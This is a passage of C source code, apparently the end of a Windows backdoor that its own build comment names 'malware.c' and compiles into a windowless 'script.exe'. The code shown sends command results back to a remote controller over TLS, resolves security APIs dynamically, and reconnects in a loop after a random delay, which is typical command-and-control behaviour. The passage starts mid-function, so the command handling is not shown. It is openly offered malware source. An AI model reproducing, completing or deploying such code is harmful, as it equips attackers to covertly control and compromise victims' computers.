            // Send output for special commands
            strcat(output, "\nEND_OF_OUTPUT");
            if (tls_send(sock, &hCtxt, output, (int)strlen(output)) == SOCKET_ERROR)
            {
                printf("[DEBUG] tls_send failed\n");
                break;
            }
        }

        printf("[DEBUG] Closing TLS connection\n");
        if (tls_initialized)
        {
            HMODULE secur32 = LoadLibraryA("secur32.dll");
            pDeleteSecurityContext DeleteSecurityContext = (pDeleteSecurityContext)get_api(secur32, "DeleteSecurityContext");
            pFreeCredentialsHandle FreeCredentialsHandle = (pFreeCredentialsHandle)get_api(secur32, "FreeCredentialsHandle");
            if (DeleteSecurityContext && FreeCredentialsHandle)
            {
                DeleteSecurityContext(&hCtxt);
                FreeCredentialsHandle(&hCred);
                printf("[DEBUG] TLS context and credentials freed\n");
            }
            FreeLibrary(secur32);
            tls_initialized = 0;
        }

        printf("[DEBUG] Closing socket\n");
        closesocket(sock);
        // Free command history
        for (int i = 0; i < cmd_history.count; i++)
            free(cmd_history.commands[i]);
        cmd_history.count = 0;
        Sleep(MIN_RECONNECT_DELAY + (rand() % (MAX_RECONNECT_DELAY - MIN_RECONNECT_DELAY)));
    }

    printf("[DEBUG] Cleaning up Winsock\n");
    WSACleanup();
    FreeLibrary(ws2_32);
    return 0;
}
// gcc malware.c -o script.exe -lws2_32 -lsecur32 -lgdi32 -lgdiplus -lole32 -loleaut32 -luuid -mwindows